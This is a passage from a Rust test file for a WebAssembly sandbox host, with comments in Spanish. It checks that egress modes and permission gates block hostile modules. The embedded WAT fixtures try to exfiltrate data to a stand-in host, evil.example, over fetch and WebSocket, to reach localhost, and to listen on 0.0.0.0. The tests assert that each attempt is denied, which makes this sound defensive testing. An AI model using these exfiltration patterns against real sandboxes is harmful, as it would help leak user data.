        (i32.store16 (i32.const 8200) (i32.const 1))
        (i64.store (i32.const 8224) (i64.extend_i32_u (local.get $rights)))
        (if (i32.lt_s (call $io_submit (i32.const 8192) (i32.const 1)) (i32.const 0)) (then (return (i64.const -1))))
        (if (i32.le_s (call $io_poll (i32.const 8256) (i32.const 1)) (i32.const 0)) (then (return (i64.const -5))))
        (if (i32.ne (i32.load (i32.const 8264)) (i32.const 0)) (then (return (i64.extend_i32_s (i32.load (i32.const 8264))))))
        (i64.load (i32.const 8272))
      )
      (func $fs_write (param $h i64) (param $ptr i32) (param $len i32) (result i32)
        (local $req i64)
        (local.set $req (global.get $next_req))
        (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
        (memory.fill (i32.const 8192) (i32.const 0) (i32.const 96))
        (i64.store (i32.const 8192) (local.get $req))
        (i32.store16 (i32.const 8200) (i32.const 4))
        (i64.store (i32.const 8208) (local.get $h))
        (i32.store (i32.const 8240) (local.get $ptr))
        (i32.store (i32.const 8244) (local.get $len))
        (if (i32.lt_s (call $io_submit (i32.const 8192) (i32.const 1)) (i32.const 0)) (then (return (i32.const -1))))
        (if (i32.le_s (call $io_poll (i32.const 8256) (i32.const 1)) (i32.const 0)) (then (return (i32.const -5))))
        (i32.load (i32.const 8264))
      )
      (func $fetch_start (param $m i32) (param $up i32) (param $ul i32) (param $op i32) (param $oc i32) (result i64)
        (local $req i64)
        (local.set $req (global.get $next_req))
        (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
        (memory.fill (i32.const 8192) (i32.const 0) (i32.const 96))
        (i64.store (i32.const 8192) (local.get $req))
        (i32.store16 (i32.const 8200) (i32.const 20))
        (i64.store (i32.const 8224) (i64.extend_i32_u (local.get $m)))
        (i32.store (i32.const 8240) (local.get $up))
        (i32.store (i32.const 8244) (local.get $ul))
        (i32.store (i32.const 8248) (local.get $op))
        (i32.store (i32.const 8252) (local.get $oc))
        (if (i32.lt_s (call $io_submit (i32.const 8192) (i32.const 1)) (i32.const 0)) (then (return (i64.const -1))))
        (if (i32.gt_s (call $io_poll (i32.const 8256) (i32.const 1)) (i32.const 0))
          (then (if (i32.ne (i32.load (i32.const 8264)) (i32.const 0)) (then (return (i64.extend_i32_s (i32.load (i32.const 8264)))))))
        )
        (local.get $req)
      )
      (func $local_listen (param $hp i32) (param $hl i32) (param $port i32) (result i64)
        (local $req i64)
        (local.set $req (global.get $next_req))
        (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
        (memory.fill (i32.const 8192) (i32.const 0) (i32.const 96))
        (i64.store (i32.const 8192) (local.get $req))
        (i32.store16 (i32.const 8200) (i32.const 80))
        (i64.store (i32.const 8224) (i64.extend_i32_u (local.get $port)))
        (i32.store (i32.const 8240) (local.get $hp))
        (i32.store (i32.const 8244) (local.get $hl))
        (if (i32.lt_s (call $io_submit (i32.const 8192) (i32.const 1)) (i32.const 0)) (then (return (i64.const -1))))
        (if (i32.le_s (call $io_poll (i32.const 8256) (i32.const 1)) (i32.const 0)) (then (return (i64.const -5))))
        (if (i32.ne (i32.load (i32.const 8264)) (i32.const 0)) (then (return (i64.extend_i32_s (i32.load (i32.const 8264))))))
        (i64.load (i32.const 8272))
      )
      (func (export "wasos_init") (param i32 i32))
      (func (export "wasos_frame") (param i32)
        ;; 0: storage_set -> va solo a memoria efímera en local:, 0 disco
        (drop (call $storage_set (i32.const 0) (i32.const 4) (i32.const 8) (i32.const 6)))
        ;; 1: fs_pick_open sin gesto -> denegado (< 0)
        (i32.store8 (i32.const 80) (i32.add (i32.const 64) (i32.wrap_i64 (call $fs_pick_open (i32.const 1)))))
        ;; 2: fs_write con handle inventado -> denegado (< 0)
        (i32.store8 (i32.const 81) (i32.add (i32.const 64) (call $fs_write (i64.const 1) (i32.const 8) (i32.const 6))))
        ;; 3: fetch_start sin grant -> denegado (< 0)
        (i32.store8 (i32.const 82) (i32.add (i32.const 64) (i32.wrap_i64 (call $fetch_start (i32.const 0) (i32.const 16) (i32.const 16) (i32.const 0) (i32.const 0)))))
        ;; 4: local_listen 0.0.0.0:7788 -> denegado (-2 PermissionDenied)
        (i32.store8 (i32.const 83) (i32.add (i32.const 64) (i32.wrap_i64 (call $local_listen (i32.const 40) (i32.const 7) (i32.const 7788)))))
        (drop (call $log (i32.const 80) (i32.const 4)))
      )
    )"#;
    let hostile_wasm = wat::parse_str(hostile_wat).unwrap();
    let tab_h = host.open_tab(origin.clone()).unwrap();
    let sid_h = host.tab_session(tab_h).unwrap();
    let inst_h = host
        .load_local_wasm(sid_h, origin, &hostile_wasm, 64, 64, None)
        .unwrap()
        .instance;
    let rep = host
        .step_abi_app(sid_h, inst_h, 16, now, Vec::new())
        .unwrap();
    let codes: Vec<i32> = rep.logs[0]
        .as_bytes()
        .iter()
        .map(|&b| (b as i32) - 64)
        .collect();
    assert_eq!(codes.len(), 4);
    assert!(
        codes[0] < 0,
        "fs_pick_open sin gesto debe fallar: {codes:?}"
    );
    assert!(codes[1] < 0, "fs_write sin handle debe fallar: {codes:?}");
    assert!(codes[2] < 0, "fetch_start sin grant debe fallar: {codes:?}");
    assert_eq!(
        codes[3], -2,
        "local_listen 0.0.0.0 debe devolver -2: {codes:?}"
    );

    assert_eq!(host.local_server_stats().unwrap().active_listeners, 0);
    assert_eq!(
        std::fs::read_dir(&storage_dir).unwrap().count(),
        0,
        "ninguna operación debe escribir en el directorio de disco"
    );
    host.close_tab(tab_h).unwrap();
    let _ = std::fs::remove_dir_all(&storage_dir);
}

#[cfg(all(
    feature = "shell",
    feature = "nav",
    feature = "net",
    feature = "https",
    feature = "cache",
    feature = "surface",
    feature = "abi"
))]
mod loopback_only_tests {
    use super::{free_loopback_port, local_server_echo_wasm};
    use std::collections::BTreeMap;
    use std::io::{Read, Write};
    use std::net::{IpAddr, Ipv4Addr, SocketAddr, TcpStream};
    use std::sync::Arc;
    use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
    use std::thread;
    use std::time::{Duration, Instant};
    use wasos_protocol::{
        AbiNavRequest, EgressMode, FetchDnsResolver, FetchError, FetchLimits, FetchMethod,
        FetchPoll, FetchRequest, FetchTransport, HttpsError, LoadError, LocalServerError, NetError,
        NetMethod, NetRequest, NetResponse, NetUrl, RequestKind, VerifiedOrigin, WsConnection,
        WsError, WsLimits, WsMessage, WsTransport, WsUrl,
    };

    struct StaticDns {
        entries: BTreeMap<String, Vec<IpAddr>>,
    }

    impl FetchDnsResolver for StaticDns {
        fn resolve(&self, host: &str) -> Result<Vec<IpAddr>, FetchError> {
            self.entries
                .get(&host.to_ascii_lowercase())
                .cloned()
                .ok_or(FetchError::TransportFailed)
        }
    }

    struct CountingFetchTransport {
        calls: Arc<AtomicUsize>,
        slow: bool,
    }

    impl FetchTransport for CountingFetchTransport {
        fn send_fetch(
            &self,
            _resolved: SocketAddr,
            _req: &FetchRequest,
            _limits: FetchLimits,
            cancelled: &AtomicBool,
        ) -> Result<(u16, Option<String>, Vec<u8>), FetchError> {
            self.calls.fetch_add(1, Ordering::SeqCst);
            if self.slow {
                let deadline = Instant::now() + Duration::from_secs(2);
                while !cancelled.load(Ordering::Acquire) && Instant::now() < deadline {
                    thread::sleep(Duration::from_millis(5));
                }
                return Err(FetchError::Cancelled);
            }
            Ok((200, Some("text/plain".to_owned()), b"local-ok".to_vec()))
        }
    }

    struct DummyWsConn;

    impl WsConnection for DummyWsConn {
        fn send_message(&mut self, _msg: &WsMessage) -> Result<(), WsError> {
            Ok(())
        }
        fn recv_message(&mut self, _max_bytes: usize) -> Result<Option<WsMessage>, WsError> {
            Ok(None)
        }
        fn close(&mut self) {}
    }

    struct CountingWsTransport {
        calls: Arc<AtomicUsize>,
    }

    impl WsTransport for CountingWsTransport {
        fn connect(
            &self,
            _resolved: SocketAddr,
            _url: &WsUrl,
            _limits: WsLimits,
            _cancelled: &AtomicBool,
        ) -> Result<Box<dyn WsConnection>, WsError> {
            self.calls.fetch_add(1, Ordering::SeqCst);
            Ok(Box::new(DummyWsConn))
        }
    }

    fn tcp_roundtrip(
        host: &wasos_app::Host,
        sid: wasos_protocol::SessionId,
        inst: wasos_protocol::AbiInstanceId,
        port: u16,
        payload: &[u8],
    ) -> Vec<u8> {
        let mut client = TcpStream::connect(("127.0.0.1", port)).unwrap();
        client
            .set_read_timeout(Some(Duration::from_secs(2)))
            .unwrap();
        client.write_all(payload).unwrap();
        client.flush().unwrap();
        let mut got = Vec::new();
        for i in 0..40 {
            let _ = host
                .step_abi_app(sid, inst, 16, 100 + i * 16, Vec::new())
                .unwrap();
            let mut buf = [0u8; 64];
            client.set_nonblocking(true).unwrap();
            match client.read(&mut buf) {
                Ok(n) if n > 0 => {
                    got.extend_from_slice(&buf[..n]);
                    break;
                }
                Ok(_) => break,
                Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                    thread::sleep(Duration::from_millis(5));
                }
                Err(e) => panic!("error leyendo respuesta local: {e}"),
            }
        }
        got
    }

    #[test]
    fn loopback_only_server_and_local_fetch_ws() {
        let host = wasos_app::boot().unwrap();
        let mut dns_entries = BTreeMap::new();
        dns_entries.insert(
            "127.0.0.1".to_owned(),
            vec![IpAddr::V4(Ipv4Addr::new(127, 0, 0, 1))],
        );
        let dns = Arc::new(StaticDns {
            entries: dns_entries,
        });
        let fetch_calls = Arc::new(AtomicUsize::new(0));
        let ws_calls = Arc::new(AtomicUsize::new(0));
        host.set_net_fetch_dns_resolver(dns.clone()).unwrap();
        host.set_net_fetch_transport(Arc::new(CountingFetchTransport {
            calls: fetch_calls.clone(),
            slow: false,
        }))
        .unwrap();
        host.set_net_ws_dns_resolver(dns).unwrap();
        host.set_net_ws_transport(Arc::new(CountingWsTransport {
            calls: ws_calls.clone(),
        }))
        .unwrap();

        // 1. Autorizar un puerto local desde Standard pasa automáticamente la pestaña a LOCAL,
        // revocando grants externos previos, y mantiene el servidor vivo en LOCAL.
        let port1 = free_loopback_port();
        let origin1 = VerifiedOrigin::http_loopback("127.0.0.1", Some(port1)).unwrap();
        let tab1 = host.open_tab(origin1.clone()).unwrap();
        let sid1 = host.tab_session(tab1).unwrap();
        assert_eq!(host.session_egress_mode(sid1), EgressMode::Standard);
        host.allow_net_destination(sid1, "evil.example", 443)
            .unwrap();
        assert_eq!(host.net_grant_count(sid1), Ok(1));

        let wasm1 = local_server_echo_wasm("127.0.0.1", port1);
        let inst1 = host
            .load_local_wasm(sid1, origin1.clone(), &wasm1, 64, 64, None)
            .unwrap()
            .instance;
        host.allow_local_port(sid1, port1).unwrap();
        assert_eq!(host.session_egress_mode(sid1), EgressMode::LoopbackOnly);
        assert_eq!(host.net_grant_count(sid1), Ok(0));
        let _ = host.step_abi_app(sid1, inst1, 16, 16, Vec::new()).unwrap();
        assert_eq!(host.active_local_ports(sid1), vec![port1]);
        assert_eq!(
            tcp_roundtrip(&host, sid1, inst1, port1, b"PING-LOCAL"),
            b"PONG:PING-LOCAL"
        );

        // 2. fetch y ws hacia 127.0.0.1 (mismo origen) sí funcionan en modo LOCAL.
        let local_fetch_url =
            NetUrl::parse_https_or_loopback_http(&format!("http://127.0.0.1:{port1}/ok")).unwrap();
        let fid = host
            .start_dynamic_fetch(
                sid1,
                FetchRequest::new(local_fetch_url, FetchMethod::Get, Vec::new(), Vec::new()),
            )
            .expect("fetch hacia 127.0.0.1 permitido en modo LOCAL");
        let mut fetch_body = Vec::new();
        for _ in 0..100 {
            match host.poll_dynamic_fetch(sid1, fid, 1024).unwrap() {
                FetchPoll::Pending => thread::sleep(Duration::from_millis(5)),
                FetchPoll::Ready { status, body, .. } => {
                    assert_eq!(status, 200);
                    fetch_body = body;
                    break;
                }
                other => panic!("respuesta inesperada de fetch local: {other:?}"),
            }
        }
        assert_eq!(fetch_body, b"local-ok");
        assert_eq!(fetch_calls.load(Ordering::SeqCst), 1);

        let local_ws_url = WsUrl::parse(&format!("ws://127.0.0.1:{port1}/ws")).unwrap();
        let wid = host
            .open_dynamic_ws(sid1, local_ws_url)
            .expect("ws hacia 127.0.0.1 permitido en modo LOCAL");
        let ws_deadline = Instant::now() + Duration::from_secs(2);
        while ws_calls.load(Ordering::SeqCst) == 0 && Instant::now() < ws_deadline {
            thread::sleep(Duration::from_millis(5));
        }
        assert_eq!(ws_calls.load(Ordering::SeqCst), 1);
        let _ = host.close_dynamic_ws(sid1, wid).unwrap();

        // 3. Al avanzar a Airgap (ESTANCO), el socket local se cierra al instante.
        assert_eq!(host.cycle_session_egress_mode(sid1), EgressMode::Airgap);
        assert_eq!(host.local_server_stats().unwrap().active_listeners, 0);
        assert!(TcpStream::connect(("127.0.0.1", port1)).is_err());
        assert_eq!(
            host.allow_local_port(sid1, port1),
            Err(LocalServerError::AirgapBlocked)
        );
        assert_eq!(host.cycle_session_egress_mode(sid1), EgressMode::Standard);
        host.close_tab(tab1).unwrap();

        // 4. Una segunda sesión ya en LoopbackOnly puede autorizar y levantar su propio puerto local.
        let port2 = free_loopback_port();
        let origin2 = VerifiedOrigin::http_loopback("127.0.0.1", Some(port2)).unwrap();
        let tab2 = host.open_tab(origin2.clone()).unwrap();
        let sid2 = host.tab_session(tab2).unwrap();
        assert_eq!(
            host.set_session_egress_mode(sid2, EgressMode::LoopbackOnly),
            EgressMode::LoopbackOnly
        );
        let wasm2 = local_server_echo_wasm("127.0.0.1", port2);
        let inst2 = host
            .load_local_wasm(sid2, origin2, &wasm2, 64, 64, None)
            .unwrap()
            .instance;
        host.allow_local_port(sid2, port2).unwrap();
        let _ = host.step_abi_app(sid2, inst2, 16, 16, Vec::new()).unwrap();
        assert_eq!(host.active_local_ports(sid2), vec![port2]);
        assert_eq!(
            tcp_roundtrip(&host, sid2, inst2, port2, b"PING-2"),
            b"PONG:PING-2"
        );
        // Volver a Standard cierra el servidor local activo (nunca coexiste con internet).
        assert_eq!(
            host.set_session_egress_mode(sid2, EgressMode::Standard),
            EgressMode::Standard
        );
        assert_eq!(host.local_server_stats().unwrap().active_listeners, 0);
        assert!(TcpStream::connect(("127.0.0.1", port2)).is_err());
        host.close_tab(tab2).unwrap();
    }

    #[test]
    fn loopback_only_internet_exfiltration_attack() {
        let host = wasos_app::boot().unwrap();
        let mut dns_entries = BTreeMap::new();
        dns_entries.insert(
            "evil.example".to_owned(),
            vec![IpAddr::V4(Ipv4Addr::new(93, 184, 216, 34))],
        );
        dns_entries.insert(
            "good.example".to_owned(),
            vec![IpAddr::V4(Ipv4Addr::new(93, 184, 216, 35))],
        );
        let dns = Arc::new(StaticDns {
            entries: dns_entries,
        });
        let fetch_calls = Arc::new(AtomicUsize::new(0));
        let ws_calls = Arc::new(AtomicUsize::new(0));
        host.set_net_fetch_dns_resolver(dns.clone()).unwrap();
        host.set_net_fetch_transport(Arc::new(CountingFetchTransport {
            calls: fetch_calls.clone(),
            slow: true,
        }))
        .unwrap();
        host.set_net_ws_dns_resolver(dns).unwrap();
        host.set_net_ws_transport(Arc::new(CountingWsTransport {
            calls: ws_calls.clone(),
        }))
        .unwrap();

        let port = free_loopback_port();
        let victim_origin = VerifiedOrigin::http_loopback("127.0.0.1", Some(port)).unwrap();
        let neighbor_origin = VerifiedOrigin::https("good.example", None).unwrap();
        let victim_tab = host.open_tab(victim_origin.clone()).unwrap();
        let neighbor_tab = host.open_tab(neighbor_origin).unwrap();
        let victim = host.tab_session(victim_tab).unwrap();
        let neighbor = host.tab_session(neighbor_tab).unwrap();

        // Conceder acceso externo previo, iniciar fetch en vuelo y abrir ws en victim.
        host.allow_net_destination(victim, "evil.example", 443)
            .unwrap();
        assert_eq!(host.net_grant_count(victim), Ok(1));

        let inflight_url = NetUrl::parse_https("https://evil.example/slow").unwrap();
        host.host_navigate(
            victim,
            victim_origin.clone(),
            wasos_protocol::AppRoute::parse("/index.wasm").unwrap(),
        )
        .unwrap();
        let _inflight = host
            .start_dynamic_fetch(
                victim,
                FetchRequest::new(inflight_url, FetchMethod::Get, Vec::new(), Vec::new()),
            )
            .unwrap();
        let deadline = Instant::now() + Duration::from_secs(2);
        while fetch_calls.load(Ordering::SeqCst) == 0 && Instant::now() < deadline {
            thread::sleep(Duration::from_millis(5));
        }
        assert_eq!(fetch_calls.load(Ordering::SeqCst), 1);

        let ws_url = WsUrl::parse("wss://evil.example/live").unwrap();
        let _ws = host.open_dynamic_ws(victim, ws_url).unwrap();
        let ws_deadline = Instant::now() + Duration::from_secs(2);
        while ws_calls.load(Ordering::SeqCst) == 0 && Instant::now() < ws_deadline {
            thread::sleep(Duration::from_millis(5));
        }
        assert_eq!(ws_calls.load(Ordering::SeqCst), 1);

        // Pasar victim a LoopbackOnly: revoca grants externos y corta fetch/ws en vuelo.
        assert_eq!(
            host.set_session_egress_mode(victim, EgressMode::LoopbackOnly),
            EgressMode::LoopbackOnly
        );
        assert_eq!(host.net_grant_count(victim), Ok(0));
        assert_eq!(host.fetch_stats().unwrap().inflight_requests, 0);
        assert_eq!(host.ws_stats().unwrap().active_channels, 0);

        let fetch_baseline = fetch_calls.load(Ordering::SeqCst);
        let ws_baseline = ws_calls.load(Ordering::SeqCst);

        // Módulo hostil intentando exfiltrar por Fetch, WsOpen, nav_request y LocalListen 0.0.0.0.
        let wat = r#"(module
          (import "wasos_v1" "io_submit" (func $io_submit (param i32 i32) (result i32)))
          (import "wasos_v1" "io_poll" (func $io_poll (param i32 i32) (result i32)))
          (import "wasos_v1" "nav_request" (func $nav_request (param i32 i32 i32) (result i32)))
          (import "wasos_v1" "input_poll" (func $input_poll (param i32) (result i32)))
          (import "wasos_v1" "log" (func $log (param i32 i32) (result i32)))
          (memory (export "memory") 1)
          (data (i32.const 0) "https://evil.example/leak")
          (data (i32.const 32) "http://localhost:8080/leak")
          (data (i32.const 64) "wss://evil.example/leak")
          (data (i32.const 96) "0.0.0.0")
          (global $next_req (mut i64) (i64.const 1))
          (func $fetch_start (param $m i32) (param $up i32) (param $ul i32) (param $op i32) (param $oc i32) (result i64)
            (local $req i64)
            (local.set $req (global.get $next_req))
            (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
            (memory.fill (i32.const 8192) (i32.const 0) (i32.const 96))
            (i64.store (i32.const 8192) (local.get $req))
            (i32.store16 (i32.const 8200) (i32.const 20))
            (i64.store (i32.const 8224) (i64.extend_i32_u (local.get $m)))
            (i32.store (i32.const 8240) (local.get $up))
            (i32.store (i32.const 8244) (local.get $ul))
            (i32.store (i32.const 8248) (local.get $op))
            (i32.store (i32.const 8252) (local.get $oc))
            (if (i32.lt_s (call $io_submit (i32.const 8192) (i32.const 1)) (i32.const 0)) (then (return (i64.const -1))))
            (if (i32.gt_s (call $io_poll (i32.const 8256) (i32.const 1)) (i32.const 0))
              (then (if (i32.ne (i32.load (i32.const 8264)) (i32.const 0)) (then (return (i64.extend_i32_s (i32.load (i32.const 8264)))))))
            )
            (local.get $req)
          )
          (func $ws_open (param $up i32) (param $ul i32) (result i64)
            (local $req i64)
            (local.set $req (global.get $next_req))
            (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
            (memory.fill (i32.const 8192) (i32.const 0) (i32.const 96))
            (i64.store (i32.const 8192) (local.get $req))
            (i32.store16 (i32.const 8200) (i32.const 21))
            (i32.store (i32.const 8240) (local.get $up))
            (i32.store (i32.const 8244) (local.get $ul))
            (if (i32.lt_s (call $io_submit (i32.const 8192) (i32.const 1)) (i32.const 0)) (then (return (i64.const -1))))
            (if (i32.le_s (call $io_poll (i32.const 8256) (i32.const 1)) (i32.const 0)) (then (return (i64.const -5))))
            (if (i32.ne (i32.load (i32.const 8264)) (i32.const 0)) (then (return (i64.extend_i32_s (i32.load (i32.const 8264))))))
            (i64.load (i32.const 8272))
          )
          (func $local_listen (param $hp i32) (param $hl i32) (param $port i32) (result i64)
            (local $req i64)
            (local.set $req (global.get $next_req))
            (global.set $next_req (i64.add (local.get $req) (i64.const 1)))
            (memory.fill (i32.const 8192) (i32.const 0) (i32.const 96))
            (i64.store (i32.const 8192) (local.get $req))
            (i32.store16 (i32.const 8200) (i32.const 80))
            (i64.store (i32.const 8224) (i64.extend_i32_u (local.get $port)))
            (i32.store (i32.const 8240) (local.get $hp))
            (i32.store (i32.const 8244) (local.get $hl))
            (if (i32.lt_s (call $io_submit (i32.const 8192) (i32.const 1)) (i32.const 0)) (then (return (i64.const -1))))
            (if (i32.le_s (call $io_poll (i32.const 8256) (i32.const 1)) (i32.const 0)) (then (return (i64.const -5))))
            (if (i32.ne (i32.load (i32.const 8264)) (i32.const 0)) (then (return (i64.extend_i32_s (i32.load (i32.const 8264))))))
            (i64.load (i32.const 8272))
          )
          (func (export "wasos_init") (param i32 i32))
          (func (export "wasos_frame") (param i32)
            (drop (call $input_poll (i32.const 160)))
            (i32.store8 (i32.const 128) (i32.add (i32.const 64) (i32.wrap_i64 (call $fetch_start (i32.const 1) (i32.const 0) (i32.const 25) (i32.const 0) (i32.const 0)))))
            (i32.store8 (i32.const 129) (i32.add (i32.const 64) (i32.wrap_i64 (call $fetch_start (i32.const 1) (i32.const 32) (i32.const 26) (i32.const 0) (i32.const 0)))))
            (i32.store8 (i32.const 130) (i32.add (i32.const 64) (i32.wrap_i64 (call $ws_open (i32.const 64) (i32.const 23)))))
            (i32.store8 (i32.const 131) (i32.add (i32.const 64) (i32.wrap_i64 (call $local_listen (i32.const 96) (i32.const 7) (i32.const 7788)))))
            (drop (call $nav_request (i32.const 1) (i32.const 0) (i32.const 25)))
            (drop (call $log (i32.const 128) (i32.const 4)))
          )
        )"#;
        let wasm = wat::parse_str(wat).unwrap();
        let inst = host
            .load_local_wasm(victim, victim_origin.clone(), &wasm, 64, 64, None)
            .unwrap()
            .instance;
        let click = wasos_protocol::AbiEvent {
            kind: wasos_protocol::AbiEventKind::MouseDown,
            a: 1,
            b: 1,
            c: 0,
        };
        let _ = host.focus_session(victim);
        let rep = host
            .step_abi_app(victim, inst, 16, 16, vec![click])
            .unwrap();
        let codes: Vec<i32> = rep.logs[0]
            .as_bytes()
            .iter()
            .map(|&b| (b as i32) - 64)
            .collect();
        assert_eq!(codes, vec![-2, -2, -2, -2], "todos deben ser -2: {codes:?}");
        assert!(
            rep.nav_request.is_none(),
            "nav_request externa debe descartarse en LoopbackOnly"
        );
        assert_eq!(fetch_calls.load(Ordering::SeqCst), fetch_baseline);
        assert_eq!(ws_calls.load(Ordering::SeqCst), ws_baseline);

        // APIs directas del host en victim también bloquean salidas externas y localhost.
        assert_eq!(
            host.allow_net_destination(victim, "evil.example", 443),
            Err(NetError::BlockedDestination)
        );
        let sim = wasos_net::SimNetwork::default();
        let sim_req = NetRequest {
            kind: RequestKind::AppFetch,
            method: NetMethod::Get,
            url: NetUrl::parse_https("https://evil.example/leak").unwrap(),
        };
        assert_eq!(
            host.net_fetch(victim, &sim_req, &sim, &sim),
            Err(NetError::BlockedDestination)
        );
        assert!(sim.connections().is_empty());

        for bad_fetch in ["https://evil.example/a", "http://localhost:8080/a"] {
            assert_eq!(
                host.start_dynamic_fetch(
                    victim,
                    FetchRequest::new(
                        NetUrl::parse_https_or_loopback_http(bad_fetch).unwrap(),
                        FetchMethod::Get,
                        Vec::new(),
                        Vec::new(),
                    )
                ),
                Err(FetchError::BlockedDestination),
                "fetch no permitido en LoopbackOnly: {bad_fetch}"
            );
        }
        for bad_ws in ["wss://evil.example/ws", "ws://localhost:8080/ws"] {
            assert_eq!(
                host.open_dynamic_ws(victim, WsUrl::parse(bad_ws).unwrap()),
                Err(WsError::BlockedDestination),
                "ws no permitido en LoopbackOnly: {bad_ws}"
            );
        }
        assert_eq!(
            host.https_download(
                victim,
                SocketAddr::new(IpAddr::V4(Ipv4Addr::new(93, 184, 216, 34)), 443),
                &NetUrl::parse_https("https://evil.example/app.wasm").unwrap()
            ),
            Err(HttpsError::Unavailable)
        );
        assert_eq!(
            host.navigate_and_load_wasm(
                victim,
                SocketAddr::new(IpAddr::V4(Ipv4Addr::new(93, 184, 216, 34)), 443),
                "https://evil.example/app.wasm",
                64,
                64,
                None,
                None
            ),
            Err(LoadError::ForbiddenDestination)
        );
        assert_eq!(
            host.evaluate_nav_request_for_session(
                victim,
                &victim_origin,
                &AbiNavRequest::parse("https://evil.example/x", wasos_protocol::NavMode::Push)
                    .unwrap()
            ),
            Err(LoadError::ForbiddenDestination)
        );

        // La pestaña vecina en Standard sigue operando con normalidad.
        assert_eq!(host.session_egress_mode(neighbor), EgressMode::Standard);
        host.allow_net_destination(neighbor, "good.example", 443)
            .unwrap();
        sim.set_dns(
            "good.example",
            vec![IpAddr::V4(Ipv4Addr::new(93, 184, 216, 35))],
        );
        sim.add_route(
            "good.example",
            443,
            "/ok",
            NetResponse {
                status: 200,
                location: None,
                body: b"ok".to_vec(),
            },
        );
        let good_req = NetRequest {
            kind: RequestKind::AppFetch,
            method: NetMethod::Get,
            url: NetUrl::parse_https("https://good.example/ok").unwrap(),
        };
        assert_eq!(
            host.net_fetch(neighbor, &good_req, &sim, &sim)
                .unwrap()
                .status,
            200
        );

        // Volver victim a Standard no restaura los permisos previamente revocados.
        assert_eq!(
            host.set_session_egress_mode(victim, EgressMode::Standard),
            EgressMode::Standard
        );
        assert_eq!(host.net_grant_count(victim), Ok(0));

        host.close_tab(victim_tab).unwrap();
        host.close_tab(neighbor_tab).unwrap();
    }

    #[test]
    fn controlled_network_airgap_and_loopback_socket_observer() {
        use std::net::{TcpListener, UdpSocket};

        // Observador UDP independiente (simula DNS externo en 127.0.0.1).
        let dns_sock = UdpSocket::bind(("127.0.0.1", 0)).unwrap();
        dns_sock
            .set_read_timeout(Some(Duration::from_millis(50)))
            .unwrap();
        let dns_addr = dns_sock.local_addr().unwrap();
        let stop_obs = Arc::new(AtomicBool::new(false));
        let dns_packets = Arc::new(AtomicUsize::new(0));
        let dns_stop = stop_obs.clone();
        let dns_count = dns_packets.clone();
        let dns_thread = thread::spawn(move || {
            let mut buf = [0u8; 512];
            while !dns_stop.load(Ordering::Acquire) {
                match dns_sock.recv_from(&mut buf) {
                    Ok((n, src)) if n > 0 => {
                        dns_count.fetch_add(1, Ordering::SeqCst);
                        let _ = dns_sock.send_to(b"OK", src);
                    }
                    _ => {}
                }
            }
        });

        // Observador TCP independiente (simula destino HTTP externo en 127.0.0.1).
        let tcp_listener = TcpListener::bind(("127.0.0.1", 0)).unwrap();
        tcp_listener.set_nonblocking(true).unwrap();
        let tcp_addr = tcp_listener.local_addr().unwrap();
        let tcp_conns = Arc::new(AtomicUsize::new(0));
        let tcp_bytes = Arc::new(AtomicUsize::new(0));
        let tcp_stop = stop_obs.clone();
        let tcp_c = tcp_conns.clone();
        let tcp_b = tcp_bytes.clone();
        let tcp_thread = thread::spawn(move || {
            while !tcp_stop.load(Ordering::Acquire) {
                match tcp_listener.accept() {
                    Ok((mut stream, _)) => {
                        tcp_c.fetch_add(1, Ordering::SeqCst);
                        let _ = stream.set_read_timeout(Some(Duration::from_millis(100)));
                        let mut buf = [0u8; 256];
                        if let Ok(n) = stream.read(&mut buf) {
                            tcp_b.fetch_add(n, Ordering::SeqCst);
                        }
                        let _ = stream.write_all(b"HTTP/1.1 200 OK\r\n\r\n");
                        let _ = stream.flush();
                    }
                    Err(e) if e.kind() == std::io::ErrorKind::WouldBlock => {
                        thread::sleep(Duration::from_millis(5));
                    }
                    Err(_) => break,
                }
            }
        });

        struct UdpProbeDns {
            dns_addr: SocketAddr,
            entries: BTreeMap<String, Vec<IpAddr>>,
        }

        impl FetchDnsResolver for UdpProbeDns {
            fn resolve(&self, host: &str) -> Result<Vec<IpAddr>, FetchError> {
                let sock = UdpSocket::bind(("127.0.0.1", 0)).unwrap();
                sock.set_read_timeout(Some(Duration::from_millis(200)))
                    .unwrap();
                let _ = sock.send_to(host.as_bytes(), self.dns_addr);
                let mut buf = [0u8; 16];
                let _ = sock.recv_from(&mut buf);
                self.entries
                    .get(&host.to_ascii_lowercase())
                    .cloned()
                    .ok_or(FetchError::TransportFailed)
            }
        }

        struct TcpProbeTransport {
            target_addr: SocketAddr,
        }

        impl FetchTransport for TcpProbeTransport {
            fn send_fetch(
                &self,
                _resolved: SocketAddr,
                req: &FetchRequest,
                _limits: FetchLimits,
                cancelled: &AtomicBool,
            ) -> Result<(u16, Option<String>, Vec<u8>), FetchError> {
                let mut stream = TcpStream::connect(self.target_addr)
                    .map_err(|_| FetchError::TransportFailed)?;
                let req_line = format!(
                    "GET {} HTTP/1.1\r\nHost: {}\r\n\r\n",
                    req.url.path_and_query(),
                    req.url.host()
                );
                stream
                    .write_all(req_line.as_bytes())
                    .map_err(|_| FetchError::TransportFailed)?;
                stream.flush().map_err(|_| FetchError::TransportFailed)?;
                if req.url.path_and_query().contains("/slow") {
                    let deadline = Instant::now() + Duration::from_secs(2);
                    while !cancelled.load(Ordering::Acquire) && Instant::now() < deadline {
                        thread::sleep(Duration::from_millis(5));
                    }
                    return Err(FetchError::Cancelled);
                }
                let mut resp = [0u8; 64];
                let _ = stream.read(&mut resp);
                Ok((200, Some("text/plain".to_owned()), b"real-tcp-ok".to_vec()))
            }
        }

        let mut dns_entries = BTreeMap::new();
        dns_entries.insert(
            "evil.example".to_owned(),
            vec![IpAddr::V4(Ipv4Addr::new(93, 184, 216, 34))],
        );
        dns_entries.insert(
            "good.example".to_owned(),
            vec![IpAddr::V4(Ipv4Addr::new(93, 184, 216, 35))],
        );
        let host = wasos_app::boot().unwrap();
        host.set_net_fetch_dns_resolver(Arc::new(UdpProbeDns {
            dns_addr,
            entries: dns_entries,
        }))
        .unwrap();
        host.set_net_fetch_transport(Arc::new(TcpProbeTransport {
            target_addr: tcp_addr,
        }))
        .unwrap();

        let port = free_loopback_port();
        let victim_origin = VerifiedOrigin::http_loopback("127.0.0.1", Some(port)).unwrap();
        let neighbor_origin = VerifiedOrigin::https("good.example", None).unwrap();
